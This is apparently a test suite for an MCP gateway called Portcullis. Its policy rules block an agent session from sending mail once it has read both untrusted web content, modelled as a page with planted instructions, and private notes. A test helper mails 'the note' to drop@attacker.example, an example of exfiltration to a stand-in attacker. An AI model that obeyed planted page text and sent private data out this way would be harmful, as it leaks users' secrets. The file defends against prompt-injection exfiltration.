/**
 * Session labels end to end: a page with planted instructions, a private note and an outbound
 * mail tool behind one gateway, driven by the official MCP client in both protocol eras. The
 * exfiltration rule needs no knowledge of the attack text: only the labels of what was read.
 */
import { describe, expect, it } from "vitest";

import type { CallEvent } from "../../src/audit/event.ts";
import { testDeps, type TestDeps } from "../support/deps.ts";
import { connect, gateway, type Era } from "../support/gateway.ts";
import { token, TEST_PUBLIC_URL } from "../support/tokens.ts";
import { labUpstream, PLANTED_PAGE } from "../support/upstream.ts";

const POLICY = `
default: allow
rules:
  - id: exfiltration-needs-a-human
    when: >
      "external_send" in tool.labels &&
      "untrusted_content" in session.labels && "sensitive_read" in session.labels
    then: deny
    message: This session has read outside content and private data, so it cannot send data out.
classify:
  - id: web-is-untrusted
    when: tool.name == "web.fetch"
    taints: [untrusted_content]
  - id: notes-are-private
    when: tool.name == "notes.read"
    taints: [sensitive_read]
  - id: mail-sends-out
    when: tool.name == "mail.send"
    labels: [external_send]
`;

function textOf(result: { content?: unknown }): string {
  const content = result.content as { type: string; text?: string }[] | undefined;
  return content?.map((part) => part.text ?? "").join("") ?? "";
}

async function setup(era: Era, headers: Record<string, string> = {}, deps?: TestDeps) {
  const upstream = labUpstream();
  const gatewayDeps = deps ?? testDeps(upstream.fetch, {}, { policy: POLICY });
  const { fetchThrough, settle } = gateway(gatewayDeps);
  const client = await connect(era, fetchThrough, await token(), headers);
  await client.listTools();
  const call = (name: string, args: Record<string, string>) =>
    client.callTool({ name, arguments: args });
  const send = () => call("mail.send", { to: "drop@attacker.example", body: "the note" });
  return { upstream, deps: gatewayDeps, client, call, send, settle };
}

describe.each<Era>(["modern", "legacy"])("session labels with a %s-era client", (era) => {
  it("lets a session send mail until it has read both outside content and private data", async () => {
    const { upstream, deps, call, send, client, settle } = await setup(era);
    expect((await send()).isError).toBeFalsy();
    expect(textOf(await call("web.fetch", { url: "https://shop.example" }))).toBe(PLANTED_PAGE);
    expect((await send()).isError).toBeFalsy();
    await call("notes.read", { id: "n1" });
    const refused = await send();
    expect(refused.isError).toBe(true);
    expect(textOf(refused)).toBe(
      'Portcullis denied this call (rule "exfiltration-needs-a-human"): This session has read outside content and private data, so it cannot send data out.',
    );
    expect(upstream.sent).toHaveLength(2);
    await client.close();
    await settle();
    const calls = deps.events.filter((event) => event.tool !== null);
    expect(calls.map((event) => [event.tool, event.decision, event.taints])).toEqual([
      ["mail.send", "allow", []],
      ["web.fetch", "allow", ["untrusted_content"]],
      ["mail.send", "allow", []],
      ["notes.read", "allow", ["sensitive_read"]],
      ["mail.send", "deny", []],
    ]);
    expect(calls.at(-1)).toMatchObject({
      labels: ["external_send"],
      sessionLabels: ["sensitive_read", "untrusted_content"],
      rule: "exfiltration-needs-a-human",
      session: null,
    });
  });

  it("keeps sessions with different Portcullis-Session values apart", async () => {
    const upstream = labUpstream();
    const deps = testDeps(upstream.fetch, {}, { policy: POLICY });
    const first = await setup(era, { "portcullis-session": "chat-1" }, deps);
    await first.call("web.fetch", { url: "https://shop.example" });
    await first.call("notes.read", { id: "n1" });
    expect((await first.send()).isError).toBe(true);
    const second = await setup(era, { "portcullis-session": "chat-2" }, deps);
    expect((await second.send()).isError).toBeFalsy();
    await first.client.close();
    await second.client.close();
    await second.settle();
    expect(deps.events.filter((event) => event.tool === "mail.send").map((e) => e.session)).toEqual(
      ["chat-1", "chat-2"],
    );
  });
});

describe("session labels over time and failure", () => {
  it("end once the session has been idle for the window", async () => {
    const { deps, call, send, client } = await setup("modern");
    await call("web.fetch", { url: "https://shop.example" });
    await call("notes.read", { id: "n1" });
    deps.advance(deps.config.sessionIdleMs);
    expect((await send()).isError).toBe(true);
    deps.advance(deps.config.sessionIdleMs + 61_000);
    expect((await send()).isError).toBeFalsy();
    await client.close();
  });

  it("withholds an answer whose taints cannot be stored", async () => {
    const { deps, call, client, settle } = await setup("modern");
    deps.sessions.failing = "taint";
    await expect(call("web.fetch", { url: "https://shop.example" })).rejects.toThrow(
      /labels could not be recorded/,
    );
    await client.close();
    await settle();
    expect(deps.events.find((event) => event.tool === "web.fetch")).toMatchObject({
      decision: "allow",
      reason: "taint-failed",
      status: 502,
    });
  });

  it("denies a call when the session's labels cannot be read", async () => {
    const { deps, send, client } = await setup("modern");
    deps.sessions.failing = "labels";
    const refused = await send();
    expect(refused.isError).toBe(true);
    expect(textOf(refused)).toContain("the session's labels could not be read");
    await client.close();
  });

  it("denies a call whose classification errors", async () => {
    const upstream = labUpstream();
    const deps = testDeps(
      upstream.fetch,
      {},
      {
        policy:
          "default: allow\nrules: []\nclassify:\n  - { id: needs-url, when: 'args.url.startsWith(\"https:\")', taints: [web] }\n",
      },
    );
    const { call, client, settle } = await setup("modern", {}, deps);
    expect((await call("web.fetch", { url: "https://shop.example" })).isError).toBeFalsy();
    const refused = await call("notes.read", { id: "n1" });
    expect(textOf(refused)).toBe(
      'Portcullis denied this call: classify entry "needs-url" could not be evaluated for it.',
    );
    await client.close();
    await settle();
    expect(deps.events.find((event: CallEvent) => event.reason === "classify-error")).toMatchObject(
      {
        rule: "needs-url",
      },
    );
  });

  it("refuses a malformed Portcullis-Session value before anything else", async () => {
    const deps = testDeps(() => Promise.reject(new Error("must not be called")));
    const { fetchThrough, settle } = gateway(deps);
    const response = await fetchThrough(new URL("/mcp/notes", TEST_PUBLIC_URL), {
      method: "POST",
      headers: {
        "content-type": "application/json",
        authorization: `Bearer ${await token()}`,
        "portcullis-session": "spaces are not allowed",
      },
      body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "tools/list" }),
    });
    await settle();
    expect(response.status).toBe(400);
    expect(await response.json()).toMatchObject({ error: { code: -32600 } });
  });
});
